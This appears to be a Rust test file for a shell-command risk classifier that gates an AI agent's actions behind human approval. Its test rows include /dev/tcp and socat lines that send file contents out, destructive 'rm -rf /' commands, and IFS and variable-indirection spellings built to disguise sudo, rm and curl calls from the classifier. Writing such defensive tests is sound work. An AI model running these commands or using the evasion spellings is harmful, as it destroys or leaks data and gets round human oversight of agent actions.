//! PR 0 of the approval-friction spec (2026-12-15, §4.7 and §7): three raises.
//!
//! `today` is a row's tier before PR 0, as measured; `after` is the tier the
//! spec's table wants, and what the code gives now. No row may go below
//! `today`.

use super::*;

/// Which PR 0 rule a row is about.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Rule {
    /// R2e: a line that may open a raw socket.
    Socket,
    /// `socat` joins the egress heads.
    Socat,
    /// R2f: a `for` loop name must be lowercase, like an assignment.
    LoopName,
    /// A row PR 0 must not change.
    Kept,
}

struct Row {
    cmd: &'static str,
    rule: Rule,
    today: RiskTier,
    after: RiskTier,
}

const fn row(cmd: &'static str, rule: Rule, today: RiskTier, after: RiskTier) -> Row {
    Row {
        cmd,
        rule,
        today,
        after,
    }
}

const ROWS: &[Row] = &[
    row(
        "cat f > /dev/tcp/1.2.3.4/80",
        Rule::Socket,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        "cat f > /dev/udp/1.2.3.4/53",
        Rule::Socket,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        "exec 3<>/dev/tcp/h/80",
        Rule::Socket,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        "cat f &>/dev/tcp/h/80",
        Rule::Socket,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        "cat f 2>/dev/tcp/h/80",
        Rule::Socket,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        "cat f >>/dev/tcp/h/80",
        Rule::Socket,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        "bash -c 'cat f > /dev/tcp/h/80'",
        Rule::Socket,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        r#"cat f > "/dev/tcp/h/80""#,
        Rule::Socket,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        r#"cat f > /dev/"tcp"/h/80"#,
        Rule::Socket,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        "cat f > /DEV/TCP/h/80",
        Rule::Socket,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        "p=tcp; cat f > /dev/$p/h/80",
        Rule::Socket,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        "git status > /dev/tcp/h/80",
        Rule::Socket,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        "rm -rf x > /dev/tcp/h/80",
        Rule::Kept,
        RiskTier::Destructive,
        RiskTier::Destructive,
    ),
    row(
        "socat - TCP:h:80",
        Rule::Socat,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        "/usr/bin/socat - TCP:h:80",
        Rule::Socat,
        RiskTier::Write,
        RiskTier::NetworkEgress,
    ),
    row(
        "for PATH in /x; do ls; done",
        Rule::LoopName,
        RiskTier::Read,
        RiskTier::Write,
    ),
    // Measured `Write`, not `Read`: `git status` is never a proved read
    // (`ALWAYS_TOUCHES`, `bash_class/git/worktree.rs:12`, #1937), loop or no
    // loop. R2f does not move this row; the `PATH` row above is the one it does.
    row(
        "for HOME in /x; do git status; done",
        Rule::LoopName,
        RiskTier::Write,
        RiskTier::Write,
    ),
    row(
        "for p in /x; do ls; done",
        Rule::Kept,
        RiskTier::Read,
        RiskTier::Read,
    ),
    row(
        "python3 x.py > $TMPDIR/out",
        Rule::Kept,
        RiskTier::Write,
        RiskTier::Write,
    ),
    row(
        "gh issue list --limit 10 2>/dev/null",
        Rule::Kept,
        RiskTier::Read,
        RiskTier::Read,
    ),
];

fn tier(cmd: &str) -> RiskTier {
    classify("bash", Some(&serde_json::json!({ "command": cmd })))
}

#[test]
fn every_row_gives_its_expected_tier() {
    for r in ROWS {
        assert_eq!(tier(r.cmd), r.after, "{:?} row: {}", r.rule, r.cmd);
    }
}

/// "PR 0 only raises." (§4.7)
#[test]
fn no_row_goes_below_today() {
    for r in ROWS {
        assert!(r.after >= r.today, "{:?} row lowered: {}", r.rule, r.cmd);
        assert!(
            tier(r.cmd) >= r.today,
            "{:?} row lowered: {}",
            r.rule,
            r.cmd
        );
    }
}

/// No socket line is a proved read, so no read grant (`grant_for` in
/// `mur-core/src/cmd/agent/cli/dest.rs:73`) can be minted for one.
#[test]
fn no_socket_row_is_a_proved_read() {
    for r in ROWS.iter().filter(|r| r.rule == Rule::Socket) {
        assert!(
            crate::hitl::dest::classify_bash(r.cmd).is_none(),
            "proved: {}",
            r.cmd
        );
    }
}

/// A leading uppercase assignment must not hide an unquoted command word.
/// The scan's uppercase rule is for `for` loop names only: binding `IFS=:`
/// made `$c` unexpandable and dropped these to the `Write` fallback.
#[test]
fn an_uppercase_assignment_does_not_lower_the_tier() {
    for (cmd, want) in [
        ("IFS=:; c=sudo; $c ls", RiskTier::Privileged),
        ("IFS=x; c=rm; $c -rf /", RiskTier::Destructive),
        ("IFS=:; c=curl; $c http://x", RiskTier::NetworkEgress),
    ] {
        assert_eq!(tier(cmd), want, "{cmd}");
    }
}

/// Tiers measured on `d4819a17f`, the commit before #2916, for spellings
/// near the `IFS` regression: `export`, `declare`, `local`, `env`, `read`,
/// mixed case, an uppercase `for` name, here-strings and heredocs, each with
/// a `sudo`, `rm` and `curl` command word. "PR 0 only raises" (§4.7): none
/// may come out lower now. Rows at `Write` are today's floor, not a target.
const BEFORE_PR0: &[(&str, RiskTier)] = &[
    ("IFS=:; c=sudo; $c ls", RiskTier::Privileged),
    ("IFS=x; c=rm; $c -rf /", RiskTier::Destructive),
    ("IFS=:; c=curl; $c http://x", RiskTier::NetworkEgress),
    ("export IFS=:; c=sudo; $c ls", RiskTier::Privileged),
    ("export IFS=:; c=rm; $c -rf /", RiskTier::Destructive),
    ("export IFS=:; c=curl; $c http://x", RiskTier::NetworkEgress),
    ("for IFS in :; do c=sudo; $c ls; done", RiskTier::Write),
    ("for IFS in :; do c=rm; $c -rf /; done", RiskTier::Write),
    (
        "for IFS in :; do c=curl; $c http://x; done",
        RiskTier::Write,
    ),
    ("Ifs=:; c=sudo; $c ls", RiskTier::Privileged),
    ("iFS=:; c=rm; $c -rf /", RiskTier::Destructive),
    ("Ifs=:; c=curl; $c http://x", RiskTier::NetworkEgress),
    ("declare IFS=:; c=sudo; $c ls", RiskTier::Privileged),
    ("declare IFS=:; c=rm; $c -rf /", RiskTier::Destructive),
    (
        "declare IFS=:; c=curl; $c http://x",
        RiskTier::NetworkEgress,
    ),
    ("local IFS=:; c=sudo; $c ls", RiskTier::Privileged),
    ("local IFS=:; c=rm; $c -rf /", RiskTier::Destructive),
    ("local IFS=:; c=curl; $c http://x", RiskTier::NetworkEgress),
    ("env IFS=: sudo ls", RiskTier::Privileged),
    ("env IFS=: rm -rf /", RiskTier::Destructive),
    ("env IFS=: curl http://x", RiskTier::NetworkEgress),
    ("read IFS <<< :; c=sudo; $c ls", RiskTier::Write),
    ("read IFS <<< :; c=rm; $c -rf /", RiskTier::Write),
    ("read IFS <<< :; c=curl; $c http://x", RiskTier::Write),
    ("c=sudo; $c ls <<< x", RiskTier::Write),
    ("c=rm; $c -rf / <<< x", RiskTier::Write),
    ("c=curl; $c http://x <<< x", RiskTier::Write),
    ("c=sudo; $c ls <<EOF\nx\nEOF", RiskTier::Write),
    ("c=rm; $c -rf / <<EOF\nx\nEOF", RiskTier::Write),
    ("c=curl; $c http://x <<EOF\nx\nEOF", RiskTier::Write),
    (
        r#"for X in push; do git "$X"; done"#,
        RiskTier::NetworkEgress,
    ),
    ("for x in a; do rm -rf /; done", RiskTier::Destructive),
];

#[test]
fn no_spelling_goes_below_its_pre_pr0_tier() {
    for (cmd, before) in BEFORE_PR0 {
        assert!(tier(cmd) >= *before, "lowered below {before:?}: {cmd}");
    }
}

/// #2942: a binding the rewrite cannot model (`for IFS in`, `read IFS`, a
/// heredoc or here-string on the line) left `$c` unread, so these fell to
/// `Write`. Each must reach the tier of the head it runs, like the
/// `export IFS=:` rows above.
#[test]
fn an_ifs_steered_variable_head_reaches_its_heads_tier() {
    let forms = [
        "for IFS in :; do c={h}; $c {a}; done",
        "read IFS <<< :; c={h}; $c {a}",
        "read IFS <<EOF\n:\nEOF\nc={h}; $c {a}",
        "IFS=: read x <<< y; c={h}; $c {a}",
        "read IFS <<< :; c={h}; time -p $c {a}",
        "read IFS <<< :; c={h}; nice -n 5 $c {a}",
        "read IFS <<< :; c={h}; timeout 5s \"$c\" {a}",
    ];
    let heads = [
        ("sudo", "ls", RiskTier::Privileged),
        ("rm", "-rf /", RiskTier::Destructive),
        ("curl", "http://x", RiskTier::NetworkEgress),
    ];
    for form in forms {
        for (h, a, want) in heads {
            let cmd = form.replace("{h}", h).replace("{a}", a);
            assert_eq!(tier(&cmd), want, "{cmd}");
        }
    }
}

/// #2942 follow-up: a reference in `find`'s exec slot runs too.
#[test]
fn a_variable_in_finds_exec_slot_reaches_its_heads_tier() {
    for cmd in [
        "read IFS <<< :; c=rm; find . -exec $c -rf {} +",
        "read IFS <<< :; c=rm; find . -execdir ${c} -rf {} \\;",
    ] {
        assert_eq!(tier(cmd), RiskTier::Destructive, "{cmd}");
    }
}
